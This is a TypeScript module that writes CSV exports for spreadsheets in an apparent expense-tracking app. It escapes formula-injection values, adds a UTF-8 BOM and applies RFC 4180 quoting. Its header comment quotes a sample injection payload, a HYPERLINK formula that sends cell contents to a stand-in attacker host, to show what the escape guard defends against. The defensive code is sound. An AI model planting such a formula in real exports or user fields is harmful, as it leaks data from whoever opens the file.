/**
 * CSV, written to be opened in a spreadsheet rather than parsed by a program
 * (PLAN 8.1: "GET /reports/export?month=&format=csv", and 8.3: "CSV opens in
 * LibreOffice").
 *
 * That audience is what makes this a module and not a `rows.join(',')`. Three
 * things go wrong when a spreadsheet opens a naively written file, and all
 * three are handled here.
 *
 * **1. A cell can be a program.** A spreadsheet treats a value starting with
 * `=`, `+`, `-`, `@`, a tab or a carriage return as a formula. An expense named
 * `=HYPERLINK("http://evil.example/"&A1,"Click")` is a working attack on
 * whoever opens the file -- and expense names, category names and notes are all
 * text the user typed, which is exactly the kind of text that ends up shared
 * with an accountant. `escapeFormula` below defuses it.
 *
 * It is worth being clear that the user is attacking only themselves here, in
 * this app -- there is no sharing feature. The guard is there because an export
 * is a file that leaves the app, and because the day a shared export appears,
 * nobody will remember to add it.
 *
 * **2. Khmer turns into mojibake.** Excel, and LibreOffice on some locales,
 * read a UTF-8 file as the system code page unless it opens with a byte-order
 * mark. A category called "ម្ហូបអាហារ" is the normal case in this app, not an
 * edge case, so `toCsv` emits the BOM.
 *
 * **3. Quoting.** RFC 4180: a field containing a comma, a quote or a newline is
 * wrapped in quotes, and quotes inside it are doubled. Line endings are CRLF,
 * which is what the RFC says and what Excel is happiest with.
 */

/** Values a cell may hold. `null` and `undefined` become an empty cell. */
export type CsvValue = string | number | null | undefined;

export interface CsvColumn<T> {
  /** The header, as it appears in the first row. */
  header: string;
  /** Pulls this column's value out of a row. */
  value: (row: T) => CsvValue;
  /**
   * Whether this column can contain text the user wrote, and so needs the
   * formula guard. Default `false`.
   *
   * Opt-in rather than always-on, because the guard would corrupt the columns
   * it is not meant for: a negative amount or a date beginning with a digit is
   * not an attack, and prefixing it would turn a number a spreadsheet can sum
   * into text it cannot.
   */
  userText?: boolean;
}

/** The characters a spreadsheet reads as "this cell is a formula". */
const FORMULA_START = /^[=+\-@\t\r]/;

/**
 * Makes a value that a spreadsheet would run into one it will only display, by
 * putting a single quote in front of it.
 *
 * The single quote is the convention every major spreadsheet understands as
 * "this is text": it is consumed on open and does not appear in the cell. It
 * does survive into a program that parses the file with a plain CSV reader,
 * which is the trade -- and the right way round, because this file is written
 * for spreadsheets and a parser can strip a leading quote far more easily than
 * a person can un-run a formula.
 */
export function escapeFormula(value: string): string {
  return FORMULA_START.test(value) ? `'${value}` : value;
}

/** RFC 4180 quoting. Only applied where it is needed, so the file stays readable. */
function quote(value: string): string {
  if (!/[",\r\n]/.test(value)) return value;
  return `"${value.replace(/"/g, '""')}"`;
}

function cell<T>(column: CsvColumn<T>, row: T): string {
  const raw = column.value(row);
  if (raw === null || raw === undefined) return '';

  const text = typeof raw === 'number' ? String(raw) : raw;

  return quote(column.userText === true ? escapeFormula(text) : text);
}

/**
 * The whole file as a string, BOM included.
 *
 * Built in memory on purpose. A month of one person's spending is hundreds of
 * rows, not millions, and a Worker streaming a response it has to hold a
 * database connection open for is a worse trade than a 50 KB string. The export
 * endpoint caps the row count rather than relying on this staying true.
 */
export function toCsv<T>(columns: CsvColumn<T>[], rows: T[]): string {
  const lines = [columns.map((column) => quote(column.header)).join(',')];

  for (const row of rows) {
    lines.push(columns.map((column) => cell(column, row)).join(','));
  }

  // A trailing CRLF, so the last row is a complete record.
  return `\uFEFF${lines.join('\r\n')}\r\n`;
}

/**
 * A `Content-Disposition` value a browser will save under the name given.
 *
 * The name is restricted to what it is allowed to contain rather than escaped,
 * because a filename is the one header value where a stray quote or newline
 * would let a caller write a header of their own. Every caller here builds the
 * name from a validated month, so this is a guard against a future one.
 */
export function attachmentFilename(name: string): string {
  if (!/^[A-Za-z0-9._-]{1,100}$/.test(name)) {
    throw new Error(`unsafe download filename: ${name}`);
  }

  return `attachment; filename="${name}"`;
}
